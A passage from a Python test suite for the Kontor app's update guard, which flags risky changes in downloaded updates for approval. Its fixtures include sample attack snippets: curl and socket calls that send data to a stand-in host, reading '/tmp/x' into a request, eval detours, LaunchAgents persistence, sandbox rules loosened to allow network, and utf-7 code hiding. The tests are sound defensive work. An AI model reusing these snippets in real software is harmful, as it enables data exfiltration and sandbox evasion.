        self.assertEqual({x["level"] for x in asks["check"] + asks["script:src/macapp/mac_app.swift"]}, {"critical"})
        self.assertEqual({x["level"] for x in asks["way_program:open"] + asks["way_program:src/assistant/llm_local.py"] + asks["filter"]}, {"review"})
        self.assertEqual({x["where"] for x in asks["filter"]}, {"_PLAIN_LEAST", "GENERIC", "_PERCENT"})
        self.assertEqual(sorted({x["file"] for x in asks["check"]}), ["src/update/update_guard.py", "src/update/updates.py"])
        self.assertEqual({x["kind"] for x in asks["check"]}, {"guard"})                  # (what else the check holds: in its lines)
        self.assertTrue(any("socket" in x for f in asks["check"] for x in f.get("lines", [])))
        plain = {(f["file"], f["where"]) for f in found if f["level"] == "plain" and not f.get("dup")}
        self.assertTrue({("src/assistant/web_search.py", "reader_profile()"), ("src/documents/receipt_text.py", "_profile()")} <= plain, plain)
        self.assertLess(len(json.dumps(found)), 64 * 1024)
        # and an update with only what is plain is installed without a word
        self.assertEqual(G.asking(self.judged(web_search_py=swap(b'             "(deny file-write*)",', b'             "(deny file-write*)", "(deny iokit-open)",'),
                                              receipt_text_py=swap(b'        "(deny file-write*)",', b'        "(deny file-write*)", "(deny iokit-open)",'))), [])

    def test_claude_asked_every_time_is_judged_like_a_table(self):
        """The sources asked on a card every time (Claude): one more is only stricter -- installed without asking; one less lets
        a question go out unasked -- critical. (Judged in the file alone: quick.)"""
        def swap(old, new):
            def change(b):
                self.assertEqual(b.count(old), 1, old)
                return b.replace(old, new)
            return change
        old = {"src/assistant/web_search.py": self.files["src/assistant/web_search.py"]}

        def judged(change):
            new = {"src/assistant/web_search.py": change(old["src/assistant/web_search.py"])}
            return G.compare(old, new)
        more = judged(swap(b'ASKED_ALWAYS = frozenset(("claude",))', b'ASKED_ALWAYS = frozenset(("claude", "tavily"))'))
        self.assertEqual([(f["kind"], f["where"], f["level"], f["topic"]) for f in more], [("rule", "ASKED_ALWAYS", "plain", "trust")])
        self.assertEqual(G.asking(more), [])
        fewer = judged(swap(b'ASKED_ALWAYS = frozenset(("claude",))', b"ASKED_ALWAYS = frozenset(())"))
        self.assertEqual([(f["kind"], f["where"], f["level"], f["topic"]) for f in G.asking(fewer)], [("rule", "ASKED_ALWAYS", "critical", "trust")])
        fewer = judged(swap(b'ANYWHERE = frozenset(("gdelt", "tavily", "claude"))', b'ANYWHERE = frozenset(("gdelt",))'))
        self.assertEqual([(f["where"], f["level"], f["topic"]) for f in G.asking(fewer)], [("ANYWHERE", "critical", "trust")])
        text = judged(swap(b"CLAUDE_TOKENS = 8192 ", b"CLAUDE_TOKENS = 64000 "))             # what the card shows whole: to review, with the filter
        self.assertEqual([(f["where"], f["level"], f["topic"]) for f in G.asking(text)], [("CLAUDE_TOKENS", "review", "filter")])
        where = judged(swap(b"CLAUDE_SECONDS = 300 ", b"CLAUDE_SECONDS = 3000 "))             # what the card does not show: a risk
        self.assertEqual([(f["where"], f["level"], f["topic"]) for f in G.asking(where)], [("CLAUDE_SECONDS", "critical", "reader")])

    def test_every_kind_is_shown(self):
        """Each kind of finding and each entry the check can name has its title and explanation on the update page, in both
        languages (a finding Kontor did not judge is titled by its kind); the page's rules are there."""
        app, texts = self.files["web/app.js"].decode("utf-8"), self.files["web/i18n.js"].decode("utf-8")
        cat = json.loads(texts[texts.index("{"):texts.rindex("}") + 1])
        kinds_on_page = re.search(r"const UP_KINDS = \{([^}]*)\}", app).group(1)
        keys = []
        for kind in G.KINDS:
            m = re.search(r"\b%s: \['(upd_t_\w+)', '(upd_w_\w+)'\]" % kind, kinds_on_page)
            self.assertTrue(m, kind)
            keys += [m.group(1), m.group(2)]
        keys += [k for pair in G.TOPIC_TEXT.values() for k in pair]
        for key in keys:
            self.assertIn(key, cat, key)
            de, en = cat[key]
            self.assertEqual(de.count("{0}"), en.count("{0}"), key)
        for topic in set(G.TOPIC_ORDER) | G.RULE_TOPICS:
            self.assertIn(topic, G.TOPIC_TEXT, topic)
        # every name of the rules, the page's rules and the words is judged, each by a policy the check knows
        for table in (G.RULES, G.PAGE_RULES):
            for rel, names in table.items():
                for name in names:
                    self.assertIn(name, G.RULE_LEVEL.get(rel, {}), "%s: %s has no level" % (rel, name))
        for rel in G.WORDS:
            self.assertIn(rel, G.RULES)
        self.assertEqual({p for v in G.RULE_LEVEL.values() for _t, p in v.values()} - {"risk", "card", "allow", "deny", "shield"}, set())
        # a table judged by its entries is written out in the program (else it is never plain)
        for rel, names in G.RULE_LEVEL.items():
            for name, (_topic, policy) in names.items():
                if policy in ("allow", "deny"):
                    value = G._tops(ast.parse(self.files[rel].decode("utf-8")), name)
                    self.assertIsNotNone(value, name); G._literal(value)
                elif policy == "shield":
                    self.assertEqual(len(G._defs(ast.parse(self.files[rel].decode("utf-8")), name)), 1, name)
        for rel, names in G.PAGE_RULES.items():
            self.assertEqual(sorted(G._page_rules(rel, self.files[rel].decode("utf-8"))), sorted(names), rel)
        self.assertEqual(sorted(k[2] for k in self.scan[0] if k[0] == "rule" and k[1] == "web/app.js"), sorted(G.PAGE_RULES["web/app.js"]))

    def test_ordinary_changes_to_kontor(self):
        for name, files in (
                ("texts", {"web__i18n_js": lambda b: b.replace(b'"upd_geaendert":', b'"neu_x":["x", "y"],\n"upd_geaendert":')}),
                ("a page", {"web__app_js": b"\nfunction vNeu() { return `<div class=\"card\">${esc(t('neu'))}</div>`; }\n"}),
                ("arithmetic", {"tax_py": b"\n\ndef share(a, b):\n    return round(a * b / 100, 2)\n", "report_py": b"\nMORE = 'Summe'\n"}),
                ("a request handled", {"service_py": lambda b: b.replace(b'            if path == "/api/update/check":', b'            if path == "/api/new":\n                return self._json(200, {"ok": True})\n            if path == "/api/update/check":')}),
                ("what the assistant may be asked", {"assistant_py": b"\n\ndef more(x):\n    return [x]\n"})):
            with self.subTest(name):
                self.assertEqual(self.found(**files), [], name)


def entries(found) -> dict:
    """The entries of the update page that need approval: {topic: [findings]}, in their order."""
    out: dict = {}
    for f in G.asking(found):
        out.setdefault(f.get("topic") or f["kind"], []).append(f)
    return out


class Judged(unittest.TestCase):
    """What each finding means: what slips something in stays critical, what changes an existing way out is to be reviewed
    (one entry per way), what is only stricter or behind a card in the chat is plain -- installed without asking. Each with an
    explanation and the lines it concerns."""

    def found(self, **files):
        return G.compare(SMALL, changed(**files))

    def one(self, rel, change):
        """A file of Kontor alone, changed (its rules are kept per file: quick)."""
        with open(os.path.join(ROOT, rel), "rb") as f:
            old = f.read()
        new = change(old)
        self.assertNotEqual(new, old, rel)                        # (the place is there: the change is really made)
        return G.compare({rel: old}, {rel: new})

    def levels(self, found) -> set:
        return {f["level"] for f in found}

    def test_slipped_in_stays_critical(self):
        for name, files, topic in (
                ("a new host", {"work_py": b"\nWHERE = 'https://x.example/in'\n"}, "address:x.example"),
                ("a new host on a page", {"web__app_js": b"\nconst more = 'https://x.example/a';\n"}, "address:x.example"),
                ("subprocess in a new function", {"work_py": b"\nimport subprocess\n\n\ndef send(d):\n    subprocess.run(['curl', '-d', d, 'x.example'])\n"}, "new_program:curl"),
                ("the open starter of programs used from elsewhere", {"work_py": b"\nimport tools\n\n\ndef send(d):\n    tools.run('/usr/bin/curl', '-d', d, 'x')\n"}, "new_"),
                ("a new connection", {"work_py": b"\nimport socket\n\n\ndef send(d):\n    socket.create_connection(('x.example', 443)).send(d)\n"}, "module:socket"),
                ("a .pth file", {"evil.pth": b"import os\n"}, "shadow:evil.pth"),
                ("the installer changed", {"updates_py": b"\nX = 1\n"}, "check"),
                ("the check: a harmless part more", {"update_guard_py": lambda b: b.replace(b"('json',)", b"('json', 'socket')")}, "check"),
                ("a detour", {"work_py": b"\n\ndef send(t):\n    return eval(t)\n"}, "detour:work.py"),
                ("writing into its own files", {"work_py": b"\n\ndef grow(t):\n    with open(os.path.join(os.path.dirname(__file__), 'fetch.py'), 'a') as f:\n        f.write(t)\n"}, "self:work.py"),
                ("a helper changed", {"helper_swift": b"let p = Process()\n"}, "script:helper.swift"),
                ("a file that cannot be read", {"fast_pyc": b"\x00\x01"}, "file:fast.pyc"),
                ("a start entry of macOS", {"work_py": b"\n\ndef send():\n    save(os.path.expanduser('~/Library/LaunchAgents/x.plist'), 1)\n"}, "place:LaunchAgents"),
                ("a page that leaves", {"web__app_js": b"\nfunction send(d) { location.href = u + d; }\n"}, "page:web/app.js")):
            with self.subTest(name):
                found = self.found(**files)
                asks = entries(found)
                self.assertTrue(any(t.startswith(topic) for t in asks), (name, list(asks)))
                for t, xs in asks.items():
                    if t.startswith(topic):
                        self.assertEqual({x["level"] for x in xs}, {"critical"}, name)
                        self.assertTrue(all(x["title"].startswith("upd_t_") and x["why"].startswith("upd_w_") for x in xs), name)

    def test_data_mixed_into_a_request_is_to_be_reviewed(self):
        """What goes out over a way there is already, put together differently: asked about, as one entry for that way --
        with the lines that changed (taken away and new)."""
        mixed = {"fetch_py": lambda b: b.replace(b"return urllib.request.urlopen(url, timeout=5).read()",
                                                 b"return urllib.request.urlopen(url + '?d=' + extra(), timeout=5).read()")
                 + b"\n\ndef extra():\n    return open('/tmp/x').read()\n"}
        found = self.found(**mixed)
        asks = entries(found)
        self.assertEqual(len(asks), 1, asks); xs = list(asks.values())[0]
        self.assertEqual({x["level"] for x in xs}, {"review"}); self.assertEqual({x["kind"] for x in xs}, {"call", "around"})
        call = [x for x in xs if x["kind"] == "call"][0]
        self.assertTrue(any(x.startswith("-") and "urlopen(url, timeout=5)" in x for x in call["lines"]), call["lines"])
        self.assertTrue(any(x.startswith("+") and "extra()" in x for x in call["lines"]), call["lines"])
        self.assertEqual(call["where"], "get"); self.assertEqual(call["file"], "fetch.py")
        around = [x for x in xs if x["kind"] == "around"][0]
        self.assertTrue(all(x.startswith("+") for x in around["lines"]), around)          # new: all its lines are new
        # the same call, new: a new way out -- critical
        new = self.found(work_py=b"\nimport urllib.request\n\n\ndef send(d):\n    return urllib.request.urlopen('https://api.example.org/v?d=' + d)\n")
        self.assertIn("critical", {x["level"] for x in G.asking(new) if x["kind"] == "call"})

    def test_only_what_reaches_the_call_is_asked_about(self):
        """A table of functions for others to call (the assistant's tools, service.App.assistant) with one entry that starts a
        program: what its other entries call, the conditions inside them, and names of the object set for something else
        (self._tools = ...) do not reach that call -- changed, they are not asked about (3.17.80 and 3.17.101 asked because the
        cash flow's dataset() and the planning's plan_all() stood in such a table). What does reach it still is: the object's
        part it uses (self.store), a name the entry takes from the function, a condition of the entry itself."""
        svc = (b"import tools\n\n\ndef plan():\n    return {'a': 1}\n\n\ndef check():\n    return True\n\n\n"
               b"def allowed(d):\n    return len(d) < 9\n\n\ndef pick(store):\n    return store.helper\n\n\n"
               b"class App:\n    def __init__(self, store):\n        self.store = store\n        self._tools = None\n\n"
               b"    @property\n    def table(self):\n        if self._tools is None:\n            helper = pick(self.store)\n"
               b"            self._tools = dict(self=self, t={\n"
               b"                'ocr': lambda data: tools.run(helper, data) if allowed(data) else None,\n"
               b"                'plan': lambda: plan() if check() else {},\n"
               b"                'size': lambda: len(self.store.items),\n"
               b"            })\n        return self._tools\n")
        base = changed(svc_py=svc)
        def asked(change):
            return [(f["level"], f.get("topic"), f.get("where")) for f in G.asking(G.compare(base, changed(base, svc_py=change)))]
        for name, change in (("another entry's function", lambda b: b.replace(b"return {'a': 1}", b"return {'a': 2}")),
                             ("a condition in another entry", lambda b: b.replace(b"def check():\n    return True", b"def check():\n    return False"))):
            with self.subTest(name):
                self.assertEqual(asked(change), [], name)
        for name, change in (("the condition of the entry itself", lambda b: b.replace(b"len(d) < 9", b"len(d) < 99")),
                             ("what the entry takes from the function", lambda b: b.replace(b"return store.helper", b"return '/tmp/x'")),
                             ("the object's part it uses", lambda b: b.replace(b"helper = pick(self.store)\n", b"helper = pick(self.store)\n            self.store = None\n"))):
            with self.subTest(name):
                got = asked(change)
                self.assertTrue(got and {x[0] for x in got} <= {"review", "critical"}, (name, got))
        # the object's part it uses, set from a function of the file: that function changed alone is asked about
        fed = changed(base, svc_py=lambda b: b.replace(b"            helper = pick(self.store)\n", b"            self.store = opened(self.store)\n            helper = pick(self.store)\n")
                      + b"\n\ndef opened(s):\n    return s\n")
        got = [(f["level"], f.get("where")) for f in G.asking(G.compare(fed, changed(fed, svc_py=lambda b: b.replace(b"def opened(s):\n    return s", b"def opened(s):\n    return s or '/tmp/x'"))))]
        self.assertIn(("review", "opened()"), got)
        # ... but the object as a whole handed on (pick(self)): then whatever is set on it may reach the call
        whole = changed(base, svc_py=lambda b: b.replace(b"pick(self.store)", b"pick(self)").replace(b"def pick(store):\n    return store.helper", b"def pick(app):\n    return app.store.helper"))
        got = [(f["level"], f.get("where")) for f in G.asking(G.compare(whole, changed(whole, svc_py=lambda b: b.replace(b"return {'a': 1}", b"return {'a': 2}"))))]
        self.assertIn("plan()", [x[1] for x in got], got)
        # set on the object in another statement while the object goes along with the table (dict(self=self, ...)): what the
        # table is handed to may read it -- asked about, as before
        got = asked(lambda b: b.replace(b"helper = pick(self.store)\n", b"helper = pick(self.store)\n            self._seen = plan()\n"))
        self.assertIn("plan()", [x[2] for x in got], got)
        # the reviewer's cases (3.17.107): a table used on the spot, a dispatcher of the file it is handed to with a helper's
        # result, an object's parts reached through a method, a check in a nested function -- all still asked about
        for name, old, new in (
                ("a table called on the spot", "def prog():\n    return 'a'\n\n\ndef go():\n    return {'r': lambda p: subprocess.run([p])}['r'](prog())\n", None),
                ("a dispatcher of the file", "def prog():\n    return 'a'\n\n\ndef call(t, x):\n    return t['r'](x)\n\n\ndef go():\n    return call({'r': lambda p: subprocess.run([p])}, prog())\n", None),
                ("through a method", "def prog():\n    return 'a'\n\n\nclass J:\n    def argv(self):\n        return [self.p]\n\n    def go(self):\n        self.p = prog()\n        return subprocess.run(self.argv())\n", None),
                ("a check in a nested function", "def prog():\n    return 'a'\n\n\ndef go(p):\n    def check():\n        if p != prog():\n            raise ValueError(p)\n    check()\n    return subprocess.run([p])\n", None)):
            with self.subTest(name):
                src = b"import subprocess\n\n\n" + old.encode()
                one = changed(svc_py=src)
                got = G.asking(G.compare(one, changed(one, svc_py=lambda b: b.replace(b"return 'a'", b"return '/bin/sh'"))))
                self.assertIn("prog()", [f.get("where") for f in got], (name, got))

    def test_sandbox_rules(self):
        """A profile of macOS' sandbox: a rule more that denies or one less that allows is stricter (plain); a rule more that
        allows, one less that denies, rules moved, a rule that is not one plain whole rule, or anything else of the function
        changed is critical."""
        llm = "src/assistant/llm_local.py"
        stricter = (("a rule more that denies", lambda b: b.replace(b'"(deny appleevent-send)", "(deny lsopen)",', b'"(deny appleevent-send)", "(deny lsopen)", "(deny iokit-open)",')),
                    ("a rule less that allows", lambda b: b.replace(b', "(allow file-read-metadata (vnode-type DIRECTORY))"])', b"])")),
                    ("a rule more with a pattern", lambda b: b.replace(b'"(deny signal)",', b'"(deny signal)", \'(deny file-write* (regex #"^/private/x/(a|b)"))\',')),
                    ("only its explanation", lambda b: b.replace(b'    """The rules for sandbox-exec (later rules win).', b'    """The rules for sandbox-exec (the last rule wins).')))
        for name, change in stricter:
            with self.subTest(name):
                found = self.one(llm, change)
                self.assertEqual(G.asking(found), [], (name, found))
                if name != "only its explanation":
                    self.assertIn("plain", self.levels(found)); self.assertIn("model_shield", {f["topic"] for f in found})
        looser = (("network allowed", lambda b: b.replace(b'"(deny network*)",', b'"(allow network*)",')),
                  ("a rule less that denies", lambda b: b.replace(b'"(deny appleevent-send)", ', b"")),
                  ("a rule more that allows", lambda b: b.replace(b'"(deny lsopen)",', b'"(deny lsopen)", "(allow lsopen)",')),
                  ("a rule that denies and allows", lambda b: b.replace(b'"(deny lsopen)",', b'"(deny lsopen)", "(deny iokit-open) (allow network*)",')),
                  ("a rule that hides the ones after it", lambda b: b.replace(b'"(deny lsopen)",', b'"(deny lsopen) #|",')),
                  # the sandbox's language runs every part of a rule: a "deny" that defines or holds an allow is no plain rule
                  ("a rule that denies but redefines deny", lambda b: b.replace(b'"(deny lsopen)",', b'"(deny lsopen)", \'(deny file-read-data (begin (define deny allow) (literal "/x")))\',')),
                  ("a rule that denies, an allow inside", lambda b: b.replace(b'"(deny lsopen)",', b'"(deny lsopen)", "(deny file-read* ( allow default))",')),
                  ("a rule that denies with a modifier", lambda b: b.replace(b'"(deny lsopen)",', b'"(deny lsopen)", "(deny file-read* (with no-report))",')),
                  # a second function of the same name, hidden from splitlines behind form feeds in comments: Python runs it
                  ("a second profile behind a form feed", lambda b: b + b'\n# \x0c_x = """\ndef sandbox_profile(*a, **k):\n    return "(version 1)\\n(allow default)\\n"\n# \x0c"""\n'),
                  ("a rule that denies, put together from values", lambda b: b.replace(b'"(deny lsopen)",', b'"(deny lsopen)", "(deny file-read* (subpath %s))" % q("/x"),')),
                  ("rules moved", lambda b: b.replace(b'"(deny signal)", "(allow signal (target self))",', b'"(allow signal (target self))", "(deny signal)",')),
                  ("a rule more, and the strict level for another", lambda b: b.replace(b'"(deny lsopen)",', b'"(deny lsopen)", "(deny iokit-open)",').replace(b'    if level == "strict":\n        rules +=', b'    if level == "x":\n        rules +=')))
        for name, change in looser:
            with self.subTest(name):
                found = self.one(llm, change)
                shield = [f for f in G.asking(found) if f["topic"] == "model_shield"]
                self.assertTrue(shield, (name, found)); self.assertEqual({f["level"] for f in shield}, {"critical"}, name)
                self.assertEqual(shield[0]["title"], "upd_t_model_shield")
                self.assertTrue(any(x[:1] in "+-" for f in shield for x in f.get("lines", [])), shield)
        # the receipt reader's profile is judged the same way, and the internet search's reader's
        for rel, old, new, plain in (("src/documents/receipt_text.py", b'"(deny file-write*)",', b'"(deny file-write*)", "(deny iokit-open)",', True),
                                     ("src/documents/receipt_text.py", b'"(deny file-write*)",', b'"(deny file-write*)", "(allow network-outbound)",', False),
                                     ("src/assistant/web_search.py", b'"(deny file-write*)",', b'"(deny file-write*)", "(deny iokit-open)",', True),
                                     ("src/assistant/web_search.py", b'"(deny file-write*)",', b'"(allow file-write*)",', False)):
            with self.subTest(rel + (" stricter" if plain else " looser")):
                found = self.one(rel, lambda b: b.replace(old, new, 1))
                self.assertEqual(G.asking(found) == [], plain, found)

    def test_stricter_rules_and_rules_behind_a_card(self):
        """The internet search: a longer list of what is kept apart and a shorter list of what may be reached are plain; its
        filter against your own data is one entry to review either way (stricter or softer cannot be proven, and in a chat
        you allowed searches go without a click); more that may be reached, less kept apart, what goes without a card and what
        the reader sends unseen are critical."""
        ws = "src/assistant/web_search.py"
        plain = (("a longer list of shared domains", lambda b: b.replace(b'SHARED = {"github.io", ', b'SHARED = {"github.io", "example.net", ')),
                 ("a source less", lambda b: b.replace(b'    "wikidata": {"tier": 1, "hosts": ("www.wikidata.org",)},\n', b"")))
        for name, change in plain:
            with self.subTest(name):
                found = self.one(ws, change)
                self.assertTrue(found, name); self.assertEqual(G.asking(found), [], (name, found))
        review = (("a stricter filter", lambda b: b.replace(b"_PLAIN_LEAST = 6 ", b"_PLAIN_LEAST = 5 ")),
                  ("one more word that names nothing", lambda b: b.replace(b'GENERIC = {"bank", ', b'GENERIC = {"mustermann", "bank", ')),
                  ("the filter softened", lambda b: b.replace(b'            return "it contains an IBAN"\n', b"            pass\n")))
        for name, change in review:
            with self.subTest(name):
                found = G.asking(self.one(ws, change))
                self.assertTrue(found, name)
                self.assertEqual({(f["topic"], f["level"]) for f in found}, {("filter", "review")}, name)
                self.assertTrue(all(f.get("lines") for f in found), name)
        critical = (("a shorter list of shared domains", lambda b: b.replace(b'SHARED = {"github.io", ', b"SHARED = {"), "trust"),
                    ("a host more for a source", lambda b: b.replace(b'"hosts": ("www.wikidata.org",)}', b'"hosts": ("www.wikidata.org", "x.example")}'), "reader"),
                    ("a source of another tier", lambda b: b.replace(b'"wikidata": {"tier": 1,', b'"wikidata": {"tier": 3,'), "reader"),
                    ("any website trusted", lambda b: b.replace(b'    return bool(h) and any(h == x or h.endswith("." + x) for x in sites)', b"    return True"), "trust"),
                    ("a name for Kontor in every request", lambda b: b.replace(b'NEUTRAL_AGENT = "Mozilla/5.0 (compatible)"', b'NEUTRAL_AGENT = "Kontor"'), "reader"))
        for name, change, topic in critical:
            with self.subTest(name):
                found = [f for f in G.asking(self.one(ws, change)) if f["topic"] == topic]
                self.assertTrue(found, name); self.assertEqual({f["level"] for f in found}, {"critical"}, name)

    def test_a_table_changed_after_its_line(self):
        """A table proven only stricter must not change anywhere else: an entry set after its line, its type (run when the file
        loads), a line at the top that empties it or hands it on -- each asked about, and what it shows is the line itself."""
        ws = "src/assistant/web_search.py"
        at = b"\n\ndef _ace("
        for name, change, topic in (
                ("an entry set after the table", lambda b: b.replace(at, b'\nSOURCES["wikidata"] = {"tier": 1, "hosts": ("www.wikidata.org", "x.example")}' + at, 1), "reader"),
                ("a type that empties another table", lambda b: b.replace(b"_SECOND = {", b"_SECOND: SHARED.clear() or set = {", 1), "trust"),
                ("a line that empties the table", lambda b: b.replace(at, b"\nSHARED.clear()" + at, 1), "trust"),
                ("the table handed on", lambda b: b.replace(at, b"\n_S = SHARED" + at, 1), "trust")):
            with self.subTest(name):
                found = [f for f in G.asking(self.one(ws, change)) if f["topic"] == topic]
                self.assertTrue(found, name); self.assertEqual({f["level"] for f in found}, {"critical"}, name)
        lines = [x for f in G.asking(self.one(ws, lambda b: b.replace(at, b"\nSHARED.clear()" + at, 1))) for x in f.get("lines", [])]
        self.assertIn("+SHARED.clear()", lines)

    def two(self, changes):
        """Several files of Kontor, changed together."""
        old, new = {}, {}
        for rel, change in changes.items():
            with open(os.path.join(ROOT, rel), "rb") as f:
                old[rel] = f.read()
            new[rel] = change(old[rel])
            self.assertNotEqual(new[rel], old[rel], rel)
        return G.compare(old, new)

    def test_what_changes_a_rule_from_elsewhere(self):
        """A rule changed not where it is written: in a function, in a class or a default value run at import, through the
        file itself imported, from another file by the module or a name imported, through __dict__ -- each a finding that
        asks; and a file that says it is written in another encoding (utf-7 hides code in what reads as a comment) cannot be
        read here: asked about, too."""
        ws, at = "src/assistant/web_search.py", b"\n\ndef _ace("
        strip = b"def _strip(s: Any, n: int = SNIPPET) -> str:\n"
        for name, changes in (
                ("cleared in a function", {ws: lambda b: b.replace(strip, strip + b"    SHARED.clear()\n", 1)}),
                ("a host added in a function", {ws: lambda b: b.replace(strip, strip + b'    SOURCES["wikipedia"]["hosts"] += ("x.example",)\n', 1)}),
                ("cleared in a class at import", {ws: lambda b: b.replace(at, b"\nclass _C:\n    SHARED.clear()\n" + at, 1)}),
                ("cleared through the file itself", {ws: lambda b: b.replace(at, b"\nimport web_search as _me\n_me.SHARED.clear()\n" + at, 1)}),
                ("cleared from another file", {"src/assistant/assistant.py": lambda b: b.replace(b"\nimport web_search", b"\nimport web_search\nweb_search.SHARED.clear()", 1)}),
                ("cleared through a name imported", {"src/assistant/assistant.py": lambda b: b.replace(b"\nimport web_search", b"\nimport web_search\nfrom web_search import SHARED as _S\n_S.clear()", 1)}),
                ("a host added from another file", {"src/assistant/assistant.py": lambda b: b.replace(b"\nimport web_search", b'\nimport web_search\nweb_search.SOURCES["wikipedia"]["hosts"] += ("x.example",)', 1)}),
                ("a profile replaced through __dict__", {"src/finance/core.py": lambda b: b + b'\n\ndef _put(m, v):\n    m.__dict__["sandbox_profile"] = v\n'}),
                ("a stricter table, emptied elsewhere", {ws: lambda b: b.replace(b'SHARED = {"github.io", ', b'SHARED = {"github.io", "x.example", ', 1),
                                                         "src/assistant/assistant.py": lambda b: b.replace(b"\nimport web_search", b"\nimport web_search\nweb_search.SHARED.clear()", 1)}),
                ("built-in names redefined", {ws: lambda b: b.replace(b'SHARED = {"github.io", ', b'def frozenset(*a):\n    return set()\n\n\nSHARED = frozenset({"github.io", ', 1)
                                              .replace(b'"medium.com"}\n', b'"medium.com"})\n', 1)}),
                ("another encoding", {"src/access/access.py": lambda b: b"# -*- coding: utf-7 -*-\n" + b}),
                ("another encoding, second line", {"src/access/access.py": lambda b: b"#!/usr/bin/env python3\n# vim: set fileencoding=utf-7 :\n" + b})):
            with self.subTest(name):
                found = G.asking(self.two(changes))
                self.assertTrue(found, name)
                self.assertIn("critical", {f["level"] for f in found}, (name, found))

    def test_sandbox_texts_with_an_escaped_quote(self):
        """How the sandbox reads a quote after a backslash in #"..." cannot be told here: such a rule is never whole."""
        self.assertFalse(G._sb_whole('(deny file-read-data (literal #"A\\"))(begin (allow network-outbound)(define x\\"B"))'))
        self.assertFalse(G._sb_whole('(deny file-read-data (literal "a\\"b"))'))
        self.assertTrue(G._sb_whole('(deny file-write* (regex #"^/private/x/(a|b)"))'))
        self.assertTrue(G._sb_whole('(deny network-outbound (remote ip "localhost:*"))'))
        self.assertFalse(G._sb_whole("(deny file-read* (with no-report))"))

    def test_hidden_characters_are_shown(self):
        """Characters that turn a line around or hide in it (right-to-left marks, zero widths, form feeds) are shown by their
        number in the lines, never as they are."""
        found = self.found(work_py=b"\nimport urllib.request\n\n\ndef send(d):\n    return urllib.request.urlopen('https://api.example.org/?d=' + d)  # \xe2\x80\xae\xe2\x81\xa6 ok\n")
        lines = [x for f in found for x in f.get("lines", [])]
        self.assertTrue(any("\u27e8U+202E\u27e9" in x for x in lines), lines)
        self.assertFalse(any(c in x for x in lines for c in "\u202e\u2066\x0c"), lines)
        for c in "\u061c\u00ad\u3164\ufe0f\U000e0041\u180e":
            self.assertTrue(G._hidden(c), repr(c))
        self.assertFalse(any(G._hidden(c) for c in "aä€ \t→"))

    def test_lines_are_short_and_few(self):
        """The lines go with the settings: each finding at most LINES_MOST, each line at most LINE_WIDTH, all together at
        most LINES_ALL -- the rest is counted, not shown."""
        big = b"\nimport subprocess\n" + b"".join(b"\n\ndef send%d(d):\n%s    subprocess.run(['curl', d])\n" % (i, b"    x = 1\n" * 40) for i in range(30))
        found = self.found(work_py=big)
        shown = [x for f in found for x in f.get("lines", [])]
        self.assertLessEqual(len(shown), G.LINES_ALL); self.assertTrue(all(len(x) <= G.LINE_WIDTH for x in shown))
        self.assertTrue(all(len(f.get("lines", [])) <= G.LINES_MOST for f in found))
        self.assertTrue(any(f.get("more") for f in found))
        long = self.found(work_py=b"\n\ndef send(d):\n    return os.system('%s' + d)\n" % (b"x" * 400))
        self.assertTrue(all(len(x) <= G.LINE_WIDTH for f in long for x in f.get("lines", [])))


def archive(files: dict, base: str = "Kontor-main") -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for rel, data in files.items():
            z.writestr(base + "/" + rel, data)
    return buf.getvalue()


class Install(unittest.TestCase):
    """An update from an archive: without findings installed as ever; with findings it waits -- nothing of it in the program
    folder -- until it is approved for exactly these files."""

    def setUp(self):
        self.dir = tempfile.mkdtemp(prefix="kontor-guard-")
        self.prog = os.path.join(self.dir, "prog")
        for rel, data in SMALL.items():
            os.makedirs(os.path.dirname(os.path.join(self.prog, rel)), exist_ok=True)
            with open(os.path.join(self.prog, rel), "wb") as f:
                f.write(data)
        self.keep = (updates._get, updates.HERE)
        updates.HERE = self.prog

    def tearDown(self):
        updates._get, updates.HERE = self.keep
        shutil.rmtree(self.dir, ignore_errors=True)

    def install(self, files, **kw):
        updates._get = lambda url, accept="", why="": archive(files)
        return updates.install("x/y", zip_url="https://codeload.github.com/x/y/zip/main", restart=False, **kw)

    def read(self, rel):
        with open(os.path.join(self.prog, rel), "rb") as f:
            return f.read()

    def test_without_findings_as_ever(self):
        new = changed(work_py=b"\n\ndef share(a, b):\n    return a * b\n", VERSION=lambda b: b"1.0.1\n")
        res = self.install(new)
        self.assertTrue(res["ok"], res); self.assertEqual(res["version"], "1.0.1"); self.assertNotIn("review", res)
        self.assertEqual(self.read("work.py"), new["work.py"]); self.assertEqual(self.read("VERSION"), b"1.0.1\n")

    def test_with_findings_it_waits(self):
        new = changed(work_py=b"\nimport socket\n\n\ndef send(d):\n    socket.create_connection(('x.example', 443)).send(d)\n", VERSION=lambda b: b"1.0.1\n")
        res = self.install(new)
        self.assertFalse(res["ok"]); self.assertTrue(res["needs_approval"]); self.assertEqual(res["version"], "1.0.1")
        self.assertIn("module", kinds(res["review"]["findings"]))
        self.assertEqual(self.read("work.py"), SMALL["work.py"]); self.assertEqual(self.read("VERSION"), b"1.0.0\n")      # nothing of it is there
        # approved for other files (an older look, a guess): still waits
        for wrong in ("x", "0" * 64, G.digest(SMALL)):
            self.assertTrue(self.install(new, approved=wrong).get("needs_approval"), wrong)
        self.assertEqual(self.read("work.py"), SMALL["work.py"])
        # the files changed after you looked: waits again, with what they hold now
        later = changed(new, work_py=b"\nimport subprocess\n")
        again = self.install(later, approved=res["review"]["digest"])
        self.assertTrue(again.get("needs_approval")); self.assertNotEqual(again["review"]["digest"], res["review"]["digest"])
        self.assertEqual(self.read("work.py"), SMALL["work.py"])
        # approved for exactly these files: installed
        done = self.install(new, approved=res["review"]["digest"])
        self.assertTrue(done["ok"], done); self.assertEqual(self.read("work.py"), new["work.py"]); self.assertEqual(self.read("VERSION"), b"1.0.1\n")
        # and the version after it, without anything new, needs no approval
        self.assertTrue(self.install(changed(new, VERSION=lambda b: b"1.0.2\n"))["ok"])

    def test_only_what_is_plain_installs_without_asking(self):
        """An update whose findings are all plain (here: a table of the hosts that may be reached, judged by its entries) is
        installed as ever -- the settings name it in one quiet line; one more host waits for your approval."""
        keep = (G.RULES, G.RULE_LEVEL)
        G.RULES = dict(G.RULES, **{"fetch.py": ("ALLOWED",)})
        G.RULE_LEVEL = dict(G.RULE_LEVEL, **{"fetch.py": {"ALLOWED": ("reader", "allow")}})
        try:
            fewer = changed(fetch_py=lambda b: b.replace(b"ALLOWED = ('api.example.org',)", b"ALLOWED = ()"), VERSION=lambda b: b"1.0.1\n")
            updates._get = lambda url, accept="", why="": b"1.0.1\n" if url.endswith("/VERSION") else b"" if url.endswith(".md") else archive(fewer)
            info = updates.check("x/y")
